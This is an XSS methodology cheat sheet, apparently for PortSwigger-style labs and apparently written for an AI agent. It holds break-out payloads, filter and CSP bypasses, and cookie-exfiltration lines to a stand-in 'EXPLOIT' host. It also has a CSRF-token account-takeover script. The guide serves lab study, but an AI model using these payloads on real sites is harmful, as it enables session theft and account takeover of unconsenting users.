# Cross-Site Scripting (XSS)

[← Back to index](../README.md) · Stage 1 (hijack a user) / Stage 2 (hijack the admin)

"Try XSS" was never the hard part — the hard part is reading **where your input lands** and breaking out of that exact context.

> **The one rule:** **Find** every reflection → **identify** the exact context it lands in → **break out** of precisely that context, nothing more. The payload is dictated by the context; it is never a guess.

## Decision tree

```mermaid
flowchart TD
  A["Inject a unique marker: claudeXSS"] --> B["Find every reflection in the response"]
  B --> C{"What context does it land in?"}
  C -->|between tags| H["HTML text"]
  C -->|inside an attribute| AT["Tag attribute"]
  C -->|inside a script string| JS["JS string"]
  C -->|inside backticks| TL["Template literal"]
  C -->|in href or src| URL["URL context"]
  C -->|only in a JS sink| DOM["DOM-based"]
  H --> F{"Tags/events filtered?"}
  F -->|no| FIRE["Fire a no-click Chrome vector"]
  F -->|yes| ENUM["Enumerate allowed tags then events"]
  ENUM --> FIRE
  AT --> FIRE
  JS --> FIRE
  FIRE --> W{"Session cookie HttpOnly?"}
  W -->|no| CK["Exfil document.cookie"]
  W -->|yes| ACT["Scrape CSRF token, force account action"]
```

## 1. Find & fingerprint the reflection

Before any payload, send a unique marker (`claudeXSS`) into each input and study how it returns.

- Search the **whole response** — a value often reflects in more than one place, each a different context.
- Inject `claude"'<>` and see which of the four come back **raw** vs HTML-encoded. Raw angle brackets → you can inject a tag. Encoded → escape the current context instead.

## 2. Break out — by context

```text
HTML text    <div>MARKER</div>      -> <img src=x onerror=alert(document.domain)>
Quoted attr  value="MARKER"         -> "><svg onload=alert(1)>   OR  " autofocus onfocus=alert(1) x="
Unquoted     value=MARKER           ->  autofocus onfocus=alert(1)
JS string    var q='MARKER'         -> '-alert(1)-'   OR  ';alert(1)//   (mind backslash escaping)
Template     `hi MARKER`            -> ${alert(document.domain)}
URL / href   href="MARKER"          -> javascript:alert(document.domain)
HTML comment <!-- MARKER -->        -> --><svg onload=alert(1)>
```

## 3. Filtered? Enumerate allowed tags & events

The PortSwigger method, pure Intruder:

1. **Tags:** Intruder `<TAG>` with the cheat-sheet tag list; the blocked ones are stripped/400, the survivor isn't.
2. **Events:** Intruder the event-handler list onto a surviving tag.
3. **Combine** into a vector; a custom tag auto-fires via a URL fragment:

```html
<xss id=x onfocus=alert(document.cookie) tabindex=1>   <!-- deliver with /?search=...#x -->
<svg><animatetransform onbegin=alert(1) attributeName=transform>
```

## 4. DOM-based XSS

No server reflection — client JS passes a **source** you control to a dangerous **sink**. Use **DOM Invader** to trace it.

| Common sources | Common sinks |
|---|---|
| `location.search` / `.hash` / `.href` | `innerHTML`, `document.write()` |
| `document.referrer` | `eval()`, `setTimeout()`, `Function()` |
| `window.name`, `postMessage` | `location` assignment, `$()` / `.html()` |

```text
Reflected DOM via eval()/JSON :  \"-alert(1)}//        (escape the app's escaping)
AngularJS (ng-app present)    :  {{$on.constructor('alert(1)')()}}
Web messages (postMessage)    :  iframe -> postMessage('<img src=x onerror=alert(1)>','*')
```

## 5. Bypasses

- **Filters:** case `<ScRiPt>`, nested `<scr<script>ipt>`, `<img onerror>` / `<svg onload>`, HTML/URL/unicode encoding.
- **CSP:** read the header → CSP Evaluator; whitelisted JSONP endpoint; injectable `<base>` (`base-uri` unset); dangling-markup exfil when scripts are fully blocked.

## 6. Weaponize — what to DO once it fires

> **Check `HttpOnly` on the session cookie first.** Set → `document.cookie` is empty, cookie theft is impossible. Not set → steal it.

```js
// Not HttpOnly — steal the cookie
<script>fetch('https://EXPLOIT/?c='+document.cookie)</script>
<img src=x onerror="new Image().src='https://EXPLOIT/?c='+document.cookie">

// HttpOnly — scrape the CSRF token and force an account takeover
<script>
fetch('/my-account').then(r=>r.text()).then(t=>{
 var c=t.match(/name="csrf" value="([^"]+)"/)[1];
 fetch('/my-account/change-email',{method:'POST',
  headers:{'Content-Type':'application/x-www-form-urlencoded'},
  body:'email=you@EXPLOIT&csrf='+c});
});</script>
```

## 7. Deliver it

- **Reflected:** exploit-server page redirects the victim — `location='https://TARGET/?search='+encodeURIComponent('...')`.
- **Stored:** plant where the victim/admin loads it; it fires on view.
- **Chrome caveat:** the victim just *visits*, so prefer no-interaction vectors (`onerror`, `onload`, `autofocus+onfocus`). Test in Burp's browser first.

## Troubleshooting

- **Reflected literally?** Not injectable here — escape the current context instead.
- **Fires but nothing returns?** Cookie is HttpOnly — force an action.
- **Doesn't run in Chrome?** Some vectors are Firefox-only; test in Burp's browser.
- **`onclick` never fires** for a visit-only victim — use `onload`/`onerror`.
- **CSP** blocks inline script → needs a CSP bypass, not a better payload.
- **Multiple reflections** — you may be breaking out of the wrong one.
